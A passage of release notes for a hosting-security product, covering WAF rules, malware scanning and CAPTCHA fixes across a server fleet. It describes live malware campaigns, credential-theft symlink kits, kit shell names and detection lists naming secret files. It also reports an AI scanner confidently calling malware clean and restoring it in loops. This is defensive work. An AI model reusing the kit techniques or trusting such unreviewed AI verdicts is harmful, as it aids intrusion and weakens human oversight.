    "fsockopen" is a translated message): clean.
  - **wp-admin/moderation.php**: identical to WordPress's: clean.
  - **5 zip files of 79-115 bytes**: only the first bytes of an archive
    (`<hex>.zip` with `flat-publisher-vox/flat-publisher-vox.php`,
    `custom-headers-contact-lite.zip` holding `photo-video-editor.php`):
    the fake-plugin campaign's copies caught while being written. Nothing
    to run or judge; the complete copies are `Archive.*` detections.
  - **Testing note**: `xpguard-agent check` skips files owned by root (the
    system's); chown a sample folder to another user first.
  - **Rollback**: `backup-0.23.9`. Portal: the update command with
    `--branch backup-0.23.9`. Agents:
    `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.9: no offline AI model; fleet clean-up findings**
  (2026-10-24). The owner: "offline system khatm kro" (the AI is only a
  real AI, through the portal; the scanner's rules are what is trained),
  and permission for the clean-ups below.
  - **Offline model removed**: `agent/internal/ml` (the built-in logistic
    model and `model.bin`), the provider "Built-in AI model (free,
    offline)", the fallback to it while the portal AI is down (files now
    wait and are asked again), `ai-train` / `ai-score`, the fleet model
    (portal `train`, `/api/ai/train`, "Train fleet model now", the delta in
    `/api/agent/ai/sync`, now always null) and the features sent with each
    file. An old `provider: builtin` becomes `portal`. The signature
    engine (rules, families, hashes, YARA, WordPress/plugin checksums) is
    untouched: it never used the model. Tables `ai_samples` and
    `ai_models` stay (unused). Tests: `TestPortalOnly`,
    `TestPortalDownNoVerdict`, `TestFleetSyncLearnsHashes`, server
    "shares verdicts with every server, and no model update".
  - **WordPress cron jobs killed** (business500, server100: wslsecurity,
    kamaltubemills, hashi, techicon, diacompk …): cPanel runs
    `jailshell -c cd /home/u/public_html/wp; php -q wp-cron.php`; the
    process monitor read `/home/u/public_html/wp;` (with the `;`) as a
    deleted script and killed it. Shell words are trimmed of `;&|'"()<>`
    and the folder of a `cd` is no script (`TestAssessLevels`).
  - **~/.cache was never scanned**: malware run by cron from
    `~/.cache/.<40 hex>` (business500 baezonco, dndsnatu) was caught only
    by a learned hash. The files directly in `~/.cache` are scanned now;
    package caches below it stay skipped (`TestFleetHomeCacheLoader`).
    Real-time does not watch it (watch limit); the daily scan covers it.
  - **PHP archives judged by their members**: composer.phar (official
    2.8.12, sha256 f446ea71…, in aroojacademy's home) and wp-cli.phar were
    `PHP.Obfuscated.HaltCompilerPayload` (suspicious; with the AI only
    advising they would stay in quarantine). A well-formed phar is parsed
    (`scanner/phar.go`): its stub and every script are judged like zip
    members (`Archive.<signature>`); a file that does not parse is judged
    as before (`TestFleetPharByMembers`; checked locally on the real
    composer.phar and wp-cli.phar, not committed).
  - **A site's .htaccess written back by a kit** (business500 masfosur
    `public_html/.htaccess`, 784 returns) was removed on every return, so
    the site lost its permalinks; it is cleaned in place now
    (`removeReturned`, `TestFleetReturnedRootHtaccessCleaned`). New
    `finding.action` "clean_htaccess" (and in the connector) puts a
    quarantined site .htaccess back without the attack's blocks.
  - **Clean-up done through the connector (owner's permission)**:
    business500 masfosur 1,810 PHPLock .htaccess files quarantined (its
    lock allows `system_log.php`, `adminfuns.php`, `classsmtps.php`,
    `phpzipincs.php` …: the kit's shells; look for them in that account).
    websoul scans of alhafeezenterpri (6 campaign files quarantined: the
    variant `plugins/drift-optimizer-x/drift-optimizer-x.php.off`
    (`PHP.Obfuscated.FunctionTable`) and `<hex>.zip` copies; the AI called
    them clean at 95-100 %); webnsofts and npcihorg were queued behind it
    (scans 167, 168: read their findings next).
    server100 aroojacademy: nothing live besides composer.phar, which the
    scan quarantined and was restored at once (the phar fix above). Its
    reinfection source is not visible from the connector (no cron or
    process events, no database findings): check the account's WordPress
    admins and `wp_options` by hand.
  - **Seen, for the owner**: websoul royaldeseobysn
    `woocommerce-multi-currency.php` (a nulled plugin, "license/update
    bypass", `PHP.Suspicious.EncodedPayload`) was flagged and put back by
    the AI every 60 s, about 5,500 times until 10-23 (the portal sent the
    AI's own verdict back as "fleet", which did not clear it). 0.23.8 ends
    such loops (the AI does not restore). server100 aiwebtoo: a cron
    downloading `recon.py` into /tmp every minute was disabled (correct).
  - **Rollback**: `backup-0.23.8`. Portal: the update command with
    `--branch backup-0.23.8`. Agents:
    `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
    0.23.8 agents get no model update from a 0.23.9 portal (their offline
    model stays as shipped).

- **Release 0.23.8: the AI only advises; scanner review of the fleet**
  (2026-10-24). The owner asked for a review of the scanner on all
  servers and then: "AI auto restore khatm kr do", the AI scans and
  comments, the owner checks its comments against the files every night
  and the scanner is trained from that review.
  - **Why**: `ai_knowledge` (clean) held 146 recent verdicts, 118 of them
    `PHP.Obfuscated.SplitFunctionName`: the fake-plugin campaign
    (`mu-plugins/drift-optimizer.php`, `drift-runner-orb.php`, wp-content
    `db.php`, `object-cache.php`, `advanced-cache.php`, `.sc_<hex>/`
    folders, `<hex>.zip` copies; every copy a new hash, 12.5 KB, 21 KB,
    45 KB, 140 KB and 1.8-2.5 MB) called "Datum Backup Ultra", "SiteCare",
    "security plugin with obfuscation for anti-tamper" at 95-100 %, while
    the same model called other copies malicious at 100 %. The agent's
    untrusted list (0.22.x) kept those files from being restored, but every
    such verdict became a "clean" training label in `ai_samples` (the fleet
    model learned the campaign is clean), and AI restores of other
    signatures stayed automatic.
  - **Agent**: a clean AI verdict (this server's or the fleet's) never
    restores a file and never clears content (`ai.isClearedVerdict`: only
    an administrator, here or on the portal, clears; `clearFalsePositive`
    removed; `restore_clean` and `--restore-clean` have no effect). Files the
    AI put back before the update stay (status `ai_restored`, verdict
    marked `ai_kept` once on start), so running sites are not broken; an
    AI verdict never replaces an administrator's or a kept one (`ai.Save`).
    "Act on confident verdicts" still applies the virus action at >= 80 %
    malicious; "Only advise" turns that off too. Settings » AI text
    changed. Tests: `TestAICleanVerdictOnlyAdvises`,
    `TestAIRestoredBeforeStaysKept`, `TestFleetCleanDoesNotRestore`.
  - **Portal training**: the fleet update trains only on files an
    administrator reviewed (`ai_kb.overridden`, the label set by hand); the
    AI's verdicts stay with the samples as comments for the review
    (`gateway.train`; server test "shares verdicts and the trained model").
    The poisoned labels are left in the table and no longer used. Nightly
    review: the connector's `ai_knowledge` / `list_findings` show the AI's
    verdict and reason; set the true verdict in AI Scanner » Shared
    knowledge, then "Train fleet model now".
  - **Symlink false positives** (open findings on business500, next to
    its PHPLock files, business600 all 68, server1): root's links (cPanel
    `/home/user -> /home2/user` and back, CageFS skeleton
    `/var/cagefs/NN/user/home2/user`, `/opt/alt/redis/etc/*.conf`), links
    to a file of the link owner's own group they may read anyway (cPanel's
    `~/logs/<domain>.bkup -> /var/log/apache2/domlogs/...`, root:<account>
    0640) and links inside the owner's own home (npm `node_modules/.bin`)
    are no longer `Symlink.OtherAccount`; open findings of such links are
    closed when the agent starts (`CloseSafeLinks`, status cleared). Kit
    links to other accounts' wp-config.php stay flagged
    (`TestFleetSystemSymlinks`, `TestFleetSymlinkTheftKit`).
  - **Checked, no engine change**: the credential kits on business300
    (jpmilk `configWDP/`, 1,983 links) and server100 (ecommupscale
    `configEMQ/`, 1,627) were last scanned by 0.23.4 (21:08 on 10-23;
    0.23.5 came at 22:01): the next daily scan removes them. business500
    masfosur: 4,200+ PHPLock .htaccess files (the kit's
    `py|exe|php|…|suspected` lock) listed, not quarantined, because one
    account passed the spike limit (500 an hour) on its own; daily scans
    skip unchanged files, so they wait for the owner's bulk quarantine
    (open item 8). Reinfection: server100 aroojacademy
    (hamdeerpremiums.store) gets a new drift-optimizer.php every few minutes
    and websoul alhafeezenterpri / webnsofts / npcihorg have open findings
    of the campaign: the account needs cleaning (cron, database, admin
    users), not a rule.
  - **Rollback**: `backup-0.23.7`. Portal: the update command with
    `--branch backup-0.23.7`. Agents:
    `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
    The old agent treats `ai_kept` rows as not cleared (those files may be
    flagged again) and the symlink findings closed by 0.23.8 stay closed.

- **Release 0.23.7: web server memory (IPDB list copies)** (2026-10-23).
  The owner had another assistant look at the RAM on cloud2.xmarthost.com
  (a customer VPS, LiteSpeed). The "3.97 GB" in the report was 3.97 %;
  the real cost was the web server: every rule that reads a list file
  with `@ipMatchFromFile` keeps its own parsed copy of it in every web
  server process (measured on Apache: ~35 MB per 240,000-entry list).
  - **The IPDB list was loaded up to ~13 times per process.** The IPDB
    POST block read `ipdb-ips.txt` once per address source (3), and the
    CAPTCHA suspects file, which held the whole IPDB list plus the recent
    bans, was read by 6 gate/slot rules, and the soft-block strict list
    held it again. Measured: 460 MB per Apache worker before, 115 MB
    after (same lists). Now the IPDB list is read 3 times (the visitor's
    own address, behind Cloudflare, behind a local proxy) by mark rules
    right after the exemptions (`renderIPDBMarks`: `tx.xg_ipdb`,
    `tx.xg_ipdb_cf`, `tx.xg_ipdb_lp`, ids 7700060/7700061/7705061), and
    every other rule tests the marks:
    - IPDB POST block (same ids and messages as before): `TX:<mark> == 1`
      plus the `rbl-exempt` check.
    - CAPTCHA gate (`!ct.All`): one rule sets `tx.xg_suspect` for
      `TX:xg_ipdb == 1` unless the address is in
      `captcha-not-suspects.txt` (IPDB entries the agent left out of the
      suspects: solved, allowed, protected), one for
      `captcha-suspects.txt`, which now holds only the suspects that are
      not on the IPDB (`CentralFiles(c, ipdb)`: S \ I and I \ S, both
      small); gate and slot rules test `TX:xg_suspect`.
    - Soft block strict: the strict list without the IPDB
      (`strictList(true)`) plus rules on the marks (7700064-7700066).
    The marks are only used when the WAF is on, the IPDB list exists and
    IPDB POST or the central CAPTCHA is on (`Manager.ipdbMarks`);
    otherwise the rules are as before. Tests: `TestIPDBListReadOnce`
    (rendering), `TestIPDBMarksOnApache` (real Apache: IPDB suspect gets
    the CAPTCHA and 403 on POST, a left-out IPDB entry opens the page, a
    suspect off the IPDB still gets the CAPTCHA and may POST). LiteSpeed
    reads the same ModSecurity rules; check `ps -o rss -C litespeed` (or
    lsphp/httpd) on cloud2 before and after the update.
  - **SQLite**: the agent database runs WAL with `synchronous(NORMAL)`
    now (FULL waited for the disk on every WAF/connection log write);
    `TestDatabaseSynchronousNormal`.
  - **Report claims checked and not changed**: agent.log rotation (the
    agent rotates it at 50 MB itself), the ModSecurity audit log size
    (cPanel's SecAuditLog settings, not ours), 7700308 and 7701308 both
    present (the proxy variant, by design), port 7780 (both CAPTCHA ports
    bind in `sync()`), portal reconnects (45 s ping exists; needs the
    error text from agent.log to act on), conn_log size (capped at 7 days
    or 200,000 rows by design). Not done, possible later: `GOMEMLIMIT` for
    the agent; one IPDB read instead of 3 with a macro (LiteSpeed's macro
    support is unverified).
  - **Rollback**: `backup-0.23.6`. Portal: the update command with
    `--branch backup-0.23.6`. Agents: on each server
    `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`
    (the next WAF apply writes the old rules back). Nothing in the
    databases changed.

- **Release 0.23.6: CAPTCHA failures, Meta's Muse agent, AI agents**
  (2026-10-23). The owner switched the CAPTCHA to ALTCHA only, customers
  still failed it, and oxannebradley.org's owner (his WordPress posts are
  made by Meta's Muse agent, whose cloud browser logs in for him) was
  locked out; the owner had whitelisted 57.141.20.0/24 ("META") on every
  server. `captcha_events` (24 h): 2,846 ALTCHA rejected, 1,320 passed,
  360 failed. Findings and engine fixes:
  - **Meta's 57.141.0.0/16 was not trusted.** Meta (AS32934, RADb) is a
    trusted service, but since audit A4 F11 only RADb routes inside the
    service's known networks count, and 57.141.0.0/16 (meta-externalagent,
    Meta-ExternalFetcher, the Muse agent's cloud browser) was not one: the
    range ended up on the IPDB (fw.check: IPDB, not trusted), its visitors
    were sent to the CAPTCHA on login pages, and its IPv6 half
    (2a03:2880::/29) was trusted. Added to Meta's known networks; a cached
    built-in list is replaced by the release's (`TestMetaAgentNetworkTrusted`,
    `TestCachedBuiltinListUpdated`). Trusted = never banned or IPDB-blocked,
    no CAPTCHA, bot rules skipped; the CRS and the shop filter rules
    (7700510, same-origin marker) still apply: the same range scraped
    nextouch.pk's filters 53 times in 2 days and is still refused.
  - **The owner's whitelist of 57.141.20.0/24 should go** once 0.23.6 runs:
    a firewall whitelist turns the WAF off for the address
    (`ctl:ruleEngine=Off`, renderExempt), so every Meta crawler and every
    Muse user in the world reached the sites with no WAF at all. AI agent
    cloud browsers (Muse, ChatGPT agent, Gemini agent) are used by anyone,
    so they are never whitelisted; trusting them (above) is the safe level.
  - **Shared networks in the portal's ALTCHA checks** (`server/src/routes/captcha.ts`):
    one person's traffic on iCloud Private Relay / WARP (104.28.0.0/15,
    2606:54c1::/32, 2a09:bac0::/29) or Meta's cloud (57.141.0.0/16,
    2a03:2880::/29) moves between addresses and families: `sameNetwork`
    treats both families of one such network as the same network,
    `allowOtherAddress` does not count them (one Meta IPv6 address had
    solved for 16 Meta IPv4 addresses an hour and was refused), and the
    daily ALTCHA allowance there is per website (`altchaKeysFor`), so
    strangers on a shared relay address cannot use up a customer's.
    Tests in `server/test/captcha.test.ts`.
  - **Site mode: solved but never let in.** On the website's own address
    (central_mode "site") the page traded the portal's ticket with
    `fetch('/.xpguard/pass')`. A visitor the firewall redirects (banned,
    IPDB-listed) still holds the browser's earlier HTTP/2 connection to the
    website, while the agent closes its connections after every answer, so
    the pass went to the website, whose WAF refused it (7700711, IPDB POST):
    109.70.100.15 solved 5 times in a minute on roxannebradley.org, each
    followed by a 403 on `/.xpguard/pass`. The page now posts to the
    CAPTCHA port itself (`captcha.passURL`: https host:7743, or http
    host:7780 for an http page), with CORS for that website only
    (`allowSiteOrigin`); the cookie has no port, so the website gets it.
    The firewall accepts the CAPTCHA ports from everyone, not only
    redirected (DNAT) connections, so a banned visitor reaches them
    directly (`TestSitePassFromWebsitePort`, firewall tests).
  - **Shared egress for IPDB POST blocks**: `waf.SharedEgressRanges` now
    has all of the relays (104.28.0.0/15 and the IPv6 halves), as the
    portal (`TestSharedEgressCoversRelays`).
  - **AI agents in the trusted list**: Google user-triggered agents
    (Google-Agent, Gemini agent mode,
    developers.google.com/static/crawling/ipranges/user-triggered-agents.json)
    and MistralAI-User (mistral.ai/mistralai-user-ips.json), both read
    with the "scan" format. ChatGPT agent and ChatGPT-User already come
    from openai.com/chatgpt-user.json; Claude, Perplexity and Meta are
    there. Not added on purpose: agents without a published list (Manus,
    Genspark, cloud-browser services such as Browserbase or Cloudflare
    Browser Rendering): trusting them would trust a whole cloud that anyone
    rents. Browsers that run on the user's own computer (Perplexity
    Comet, ChatGPT Atlas, Claude in Chrome) come from the user's own
    connection and need nothing. The container used for 0.23.6 could not
    reach these URLs: check `trusted.status` on a server after the update
    (source "official", addresses > 0); an unreachable list shows
    "none" and changes nothing.
  - **Still to watch**: 23.82.99.148 (279 failed checks on
    glasgowfitness.com) and 43.172/43.173.x (Tencent cloud solving for its
    own neighbours) are bots; the failures are correct.
  - **Rollback**: `backup-0.23.5`. Portal: the update command with
    `--branch backup-0.23.5`. Agents: on each server
    `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
    Nothing in the databases changed.

- **Release 0.23.5: fixes from three server reports** (2026-10-23). The
  owner had another assistant inspect business200 (mypowerfulserver),
  business200 (websoulhostservers) and server1 (superfastcloudhosting)
  read-only; every claim was checked against the code and the live fleet
  (connector) first. Fixed in the engine, each with a regression test:
  - **Agent memory (3 GB)**: `agent.profile` on business200 and server1
    showed 3,065 MB in `IPTables.IPDBCounters`. The counter map's keys were
    substrings of the whole `ipset list` output, so every remembered entry
    kept one poll's output (~25 MB) alive. Keys are copies now and only the
    entries counted in the last reading are remembered
    (`TestIPSetCounterKeysAreCopies`, `TestIPDBHitsForgetsOldEntries`).
    The IPDB list minus protected addresses (250,000 entries compared with
    every protected address on each call, a fifth of a core) is built once
    per list version (`ipdbEntries`).
  - **AI restore loop**: a cached *fleet* "clean" verdict restored a
    quarantined file, but the scanner does not honour another server's AI
    (audit), so it flagged the file again a minute later: 1,445 rounds for
    aiomatic-automatic-ai-content-writer.php on business200. A finding whose
    content only the fleet found clean is now judged by this server's AI,
    and `clearFalsePositive` restores only on verdicts `ai.Clears` accepts
    (`TestFleetCleanFindingAskedHere`, `TestFleetCleanDoesNotRestore`).
  - **WAF settings rolled back on LiteSpeed**: on cPanel + LiteSpeed the
    test is `restartsrv_httpd --check`, which said "The httpd service is
    down" while LiteSpeed restarted (13 rollbacks a day on business200).
    That answer is asked again (3 x 10 s); if LiteSpeed is still down the
    rules (not yet loaded) are kept, LiteSpeed is restarted and checked
    again, and only a failure after that rolls back. A real refusal still
    rolls back at once (`TestLiteSpeedDownDuringRestartKeepsRules`,
    `TestLiteSpeedStillDownRestartsAndChecks`, `TestRefusedRulesStillRollBack`).
  - **"xpguard-waf.conf missing" (report K1)**: not a bypass. On cPanel,
    LiteSpeed loads the rules through modsec2.user.conf (the self test on
    business200 answered 403, CRS 4.30 active). The WebAdmin rule set
    "xPGuard" naming xpguard-waf.conf is a leftover of the stand-alone
    instructions and is switched off (`enableCensorship 0`). When such a
    rule set names a missing file, the agent now writes an empty
    commented file so LiteSpeed never fails if someone switches it on
    (`TestStaleLiteSpeedRuleSetGetsStub`).
  - **Credential theft kits (symlinks)**: folders of links such as
    `configTGQ/<account>-WordPress-public_html.txt` to every account's
    wp-config.php, .env and .accesshash (server1: 265,966 links, business300
    jpmilk 1,983, server100 ecommupscale 1,627) were only reported. A link
    to another account's files is now removed whenever the virus action is
    quarantine or disable (status "quarantined", qpath `link:<target>`;
    the target is never touched; Restore makes the link again with its
    owner; manual Quarantine of a link works too). Dangling links into
    another account's home that name a secret file (wp-config.php, .env,
    .accesshash, config.php, .my.cnf…, `scanner.SecretFileName`) count too:
    kits make one for every account and most targets do not exist yet
    (`TestFleetSymlinkTheftKit`).
  - **PHP upload through the WordPress uploaders (report bypass 1)**: a
    malicious plugin uploaded with a stolen admin session on business200
    passed because CRS 933110 scores 5 (threshold 10). New rule 7700315:
    a PHP file (php, phtml, phar, pht, phps) sent to update.php
    (upload-plugin/upload-theme), async-upload.php, media-new.php,
    upload.php, plugin-install.php or theme-install.php is refused: those
    only take zips and media. New rules watch until approved (open item 7);
    `TestWPPackagePHPOnApache` (real Apache + CRS; a control run with the
    rule off lets the PHP upload through).
  - **Padded web shells over the size limit**: PHP files (php, phtml,
    php3-8, pht, inc) over `max_file_size_mb` were never read. They are
    judged by their first and last 2 MB; official plugin files (whole-file
    checksum) stay trusted; other big scripts (JS bundles) stay unread
    (`TestFleetPaddedBigPHP`).
  - **CMS auto-update loop**: `wp plugin update` answers "already updated"
    when WordPress sees no newer release (premium or closed plugins), the
    version stayed and the update ran on every scan (business200: 774 times
    for template-kit-import, 1,962 failures). One try a week per site and
    installed version (KV `cms_update_try|…`), and only a real update is
    reported (`TestAutoUpdateNotRepeated`).
  - **Backup copies**: extracted cPanel backups in a home
    (`backup-M.D.YYYY_HH-MM-SS_user/`) and `softaculous_backups` are not
    watched in real time (`scanner.BackupFolder`; scheduled scans still
    check them) and not searched for CMS sites, whose old database logins
    gave hundreds of "Access denied" database checks a day
    (`TestDiscoverSkipsBackupCopies`).
  - **CAPTCHA port log spam**: scanners probing the public CAPTCHA HTTPS
    port wrote one "TLS handshake error" line each (235,000 in agent.log on
    business200); they are counted (`captcha.HandshakeErrors`), other server
    errors still logged (`TestHandshakeErrorsNotLogged`). The port stays
    public: site mode sends visitors to it.
  - **Audit false positives**: PHP 7.4-8.1 builds whose package changelog
    names CVE-2026-109618 (CloudLinux/cPanel backports) are no longer
    listed as open to PHP2Shell; a build from 2026-10-21 or later without
    the note is a "low" check item (`rpm -qf`; `TestPHPCVEsBackportedBuilds`).
    A private key header alone (README, JS bundles) is no longer a leaked
    key: the key body must follow (`TestLeakedKeyNeedsItsBody`).
  - **Checked and not changed** (claims that were wrong or are settings):
    the WooCommerce `LanguageFactory.php` "false positive" on server1 is a
    real dropper (writes a request-supplied XOR payload to a temp folder
    and includes it): it stays quarantined. IPv6 CAPTCHA redirect counters
    at 0 are expected (only addresses on the ban or IPDB lists are sent
    there, and the IPDB is mostly IPv4). agent.log is rotated by the agent
    at 50 MB. AI failures fall back to the built-in model and are asked
    again later. `block_php_upload`, the anomaly threshold, PK in ignored
    countries, quarantine retention and `max_file_size_mb` are per-server
    settings for the owner; cPanel's modsec_audit logrotate is not
    xPGuard's. Report items about account clean-up (business500
    masfosur PHPLock .htaccess files, the three symlink accounts, s5
    reinfection) are open item 8.
  - **Testing notes**: on a fresh Ubuntu container install `apache2
    libapache2-mod-security2 ipset yara iproute2`, then **remove the
    `modsecurity-crs` package** (Debian's CRS 3 loads next to ours and
    doubles the scores), clone CRS v4.18.0 (the suite's reference) for
    `XG_CRS_DIR`, and run each Apache test on its own with Apache stopped
    and `/etc/apache2/conf-*/xpguard-waf.conf` removed in between (the CRS
    tests leave the include). All 22 Apache tests pass on CRS 4.18; on CRS
    4.30 `TestExclusionsWithCRS`'s control check ("checkout passes even
    without the exclusion") fails, on 0.23.4 too: CRS 4.30 no longer flags
    that request.
  - **Rollback**: `backup-0.23.4` is the 0.23.4 code. Portal: the update
    command with `--branch backup-0.23.4`. Agents keep the previous binary
    after an update; on each server:
    `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`
    (or reinstall from the rolled-back portal's install command). A link
    quarantined by 0.23.5 cannot be restored by 0.23.4 (it has no
    `link:` support); nothing else in the database changed.

- **ModSecurity chains**: a `ctl:` action runs on its own link's match, so
  it must sit on the **last** link of a chain, never on the first.
  `TestNoCtlOnChainStarters` guards this.
- **LiteSpeed's ModSecurity** does not reliably honour rule removal (by tag,
  ID range or "Allow on this site"). Use a disruptive `allow` instead; the
  WHMCS admin-save rules 7700027 and 7700028 work this way. Raising the
  anomaly threshold with `setvar` does work there (soft blocking proves it).
- **Logged-in WordPress users** are marked once, at the top of the rules
  (`wpUserSetup`, ids 7700046-7700049 and 7701046): `tx.xg_wp_user` (any
  login cookie) and `tx.xg_wp_editor` (a real 32-hex login cookie, or the
  block editor's `X-WP-Nonce` sent same-origin from the site's own
  wp-admin). Rules test these variables, never
  `&REQUEST_COOKIES_NAMES:/…/` (on LiteSpeed, editors were not recognised
  and their saves got 403; fixed in 0.22.6).
- **Learned exclusions**: only an administrator switches one on
  (`Accepted`). Attack-rule exclusions the old "auto" mode switched on by
  itself go back to "suggested" (0.22.6); protocol rules (911-921) stay.
- **CRS settings**: allowed content types (900220) and restricted extensions
  (900240) are set in `agent/internal/waf/level.go`.
- **Content type policy** (0.22.7): CRS 920420 is removed at config time
  (`SecRuleRemoveById 920420 930140`) and replaced by our own rule 7700052
  (`contentTypeSetup`), which scores the same but logs the content type it
  refused (`logdata`, shown as "Content-Type: …" in WAF logs). The learned
  920420 exclusions and the iclock and site-beacon rules also remove 7700052.
  930140 (the dot-file rule) blocked real CSS such as `.crush.css`; the
  sensitive-files rule covers the AI tool folders instead.
- **Whitelisted countries in the WAF** (0.22.7): visitors from a
  whitelisted country (portal, Firewall » Whitelist countries) are treated
  like verified visitors (rule 7700054, file `crs-country-ips.txt`): no soft
  block, and CRS blocks only at twice the threshold. They are also exempt
  from IPDB POST blocks. Real attacks still score above the relaxed
  threshold.
- **Answers to the server's own connections** (0.22.9): the firewall
  accepts reply packets (`ct direction reply` / `--ctdir REPLY`) before the
  IPDB, deny, ban and country drops. Before, a site calling a third-party
  API whose cloud address was on the IPDB (seen on business200:
  54.215.31.113, AWS, answering from port 443) never got the answer, and
  the site hung. `TestAnswersFromListedAddressesOnKernel` covers it.
- **CAPTCHA log review** (0.22.17): after 0.22.15 the log showed cloud
  solvers (43.119.x Tencent, 47.82.x Alibaba) refused while passing bot
  addresses for globalincidenttracker.com, but also real people refused
  (CGNAT neighbours 103.70.171.228/229, Cloudflare WARP / iCloud Private
  Relay 104.29.194.57 for 104.29.197.209) and data-centre addresses
  passing ALTCHA on their own address (Hetzner, Scaleway). The ALTCHA
  fallback now accepts the visitor's own network (`sameNetwork`: same
  /24, /48, or both in 104.28.0.0/15) and refuses hosting/cloud
  addresses (AbuseIPDB usage type or score >= 50, cached 7 days, 200
  checks a day; open when no key). 0.22.15 had also reformatted
  captcha.ts, mcp.ts, captcha.test.ts and CaptchaPage.tsx with default
  prettier (double quotes); they are back in the repository's style.
  Never run prettier without the repository's style: there is no
  prettier config, so it rewrites whole files.
- **Background settings apply** (0.22.18): `settings.set` saves and
  returns at once (`apply.state: applying`); the firewall, WAF, DDNS and
  ClamAV apply runs in the background, one at a time, saves made meanwhile
  coalesced into one more run. `settings.apply_status` gives the state;
  the web pages poll it and toast the result, and a failed apply (or one
  running over 15 minutes, or a WAF warning) shows as a "Settings" item
  in the dashboard problems bell. Central config, host trust and the
  tests (`syncSettings`) still apply synchronously.
- **Repeated CAPTCHA passes** (0.22.18): pakshaheens.com showed the same
  visitor passing Turnstile 4 times in 2 minutes. The pass reached the
  agent but LiteSpeed's graceful restart left old processes (keep-alive)
  serving the challenge. A second pass for an address already passed now
  forces a reload (`WAF.RefreshPasses`, at most once per 20 s) and on
  LiteSpeed the pass answer waits `PassSettle` (3 s) so the visitor's
  retry lands on the new processes.
- **WAF settings page speed** (0.22.19): the Rule packages and rule list
  waited for `waf.status`, which counted a week of the WAF log twice (rule
  hits for the catalog and again for the packages) plus four totals: seconds
  on busy servers (business200: ~1M events a week). Counts are now cached a
  minute and refreshed in the background (stale counts served meanwhile),
  warmed at agent start, and the catalog is built once per request.
  `TestPackageCountsCached`.
- **Malware.Expert removed** (0.22.19, owner's decision): no presets, no
  CRS/own-rules replacement, no vendor rules page, no recaptcha/RBL logic,
  no trusted-service entry. Portal refuses ME feeds/vendors and drops stored
  ones on read; agent drops them from any configuration it gets and removes
  (`modsec_remove_vendor`) a WHM vendor it added for ME. Agents that still
  report `own_replaced_by` are resynced and get our rules and CRS back.
  The generic remote-feed and WHM-vendor mechanisms stay.
- **Comment spam** (0.22.20): xmarthost.com/blog had 1,554 comments held
  for moderation (SEO spam: keyword name, HTML link in the text, the same
  shop as website). Three WordPress rules on wp-comments-post.php (also
  WooCommerce reviews), new rules so they only watch until approved:
  7700331 posted without Origin and Referer (every browser sends Origin on
  a form POST), 7700332 an HTML link plus a filled website field (+1000:
  BBCode [url=]), 7700333 four or more "://" in one comment (regex without
  lookahead or deep backtracking). The comment text is logged (logdata) so
  the watch report shows what would be refused. Not done on purpose:
  language or keyword lists (Urdu/Arabic comments are real), CAPTCHA on
  comment POSTs (the comment would be lost). `commentspam_test.go` (also
  through Apache + CRS with XG_CRS_DIR).
- **CAPTCHA domain behind a front proxy** (0.22.21): recaptcha.world now
  points (Cloudflare, proxied) to business600, whose LiteSpeed proxies it
  (External App `xpguard_portal` = https://162.55.6.159:443, `.htaccess`
  `[P]` rule) to the portal on business900, so abuse mail for the domain no
  longer goes to Hetzner. The portal still matches the Host header and
  takes the visitor from CF-Connecting-IP; nothing changed in xPGuard's
  configuration. With the extra hop every visitor reached `GET /v` from
  the same address and shared its 60/10 min limit (429s in the proxy log):
  the page is now limited per visitor (`visitorIP`), like the ALTCHA and
  verify routes. Rollback: point the DNS back to 162.55.6.159.
- **CAPTCHA links with a double slash** (0.22.22): the proxy log showed
  400s for real agent links like `u=//blog/wp-includes/wlwmanifest.xml`
  (a visitor or crawler on site.com//…). `parseParams` now keeps one
  leading slash: the way back is always `https://<h><u>`, so this never
  leaves the site. `/v/verify` still refuses a `//` path sent by hand.
- **Slow CAPTCHA pass / "could not confirm the check"** (0.22.23): on
  LiteSpeed every pass needs a graceful restart, at most one per gap. The
  wait happened inside the reload, after the pass list was rendered, so a
  pass arriving during another's wait went out a full gap later (minute +
  minute + restarts > the portal's 90 s: seen on business100 for
  3dcrafthub.com). `centralPassFor` now waits `WAF.PassReloadWait()` first
  and then renders, so passes arriving meanwhile share the reload; the
  LiteSpeed pass gap is 30 s instead of 60. `TestPassReloadWait`.
- **"The check failed" after ~50 s behind the front proxy** (0.22.24):
  business600's LiteSpeed proxy sent `/v/verify` again while the first
  request still waited for the site's server (LiteSpeed reload). A check is
  accepted once, so the repeat answered "The check failed" and the browser
  showed that, while the first request let the visitor in (passes logged
  at the same millisecond). `/v/verify` now gives a repeat of a request
  still in progress (same link, visitor and solution) the first request's
  answer. Proxy setting: External App `xpguard_portal` Initial Request
  Timeout 120 (more than the portal's 90 s).
- **Full audit, first fix release** (0.23.0): ten module reviews
  (`docs/audit/A1..A10`, 156 findings) and fixes by area; status and what
  is still open in `docs/AUDIT.md` and GitHub issues #2-#11. Notable
  behaviour changes: the portal trusts proxy headers only from this host,
  private networks, Cloudflare and the master's own servers
  (`server/src/proxy.ts`, `TRUST_PROXY_IPS` for more); agents refuse
  downgrades and non-https updates (rollback to an older portal no longer
  downgrades agents) and fall back to `xpguard-agent.prev` after 3 failed
  starts; customers never read the master's IPDB, keys, knowledge base or
  WAF feed keys; file actions never follow an account's links; the WAF
  fixes of A3 were reverted (they weakened blocking in the Apache tests)
  and are still open.
- **Shop filter botnet** (0.23.4): business900 had 74 LiteSpeed
  restarts in a day: blacksoulltd.com got ~800 filter-URL requests a
  minute (`?filter_cat=…&filter_color=…&filter_size=…`) from ~28,000
  addresses with browser User-Agents, no cookies and a Referer; lsphp hit
  the account's LVE memory (OOM kills) and the 503 watchdog restarted
  LiteSpeed. Rule 7700510/7701510 let any Referer through. Now only a
  same-site browser signal exempts a cookie-less request: Sec-Fetch-Site
  same-origin with no Referer (+2000) or with this site's Referer (+5000).
  The rule still watches until it is approved in the portal (open item 1).
  Another assistant also added a .htaccess block and .user.ini limits to
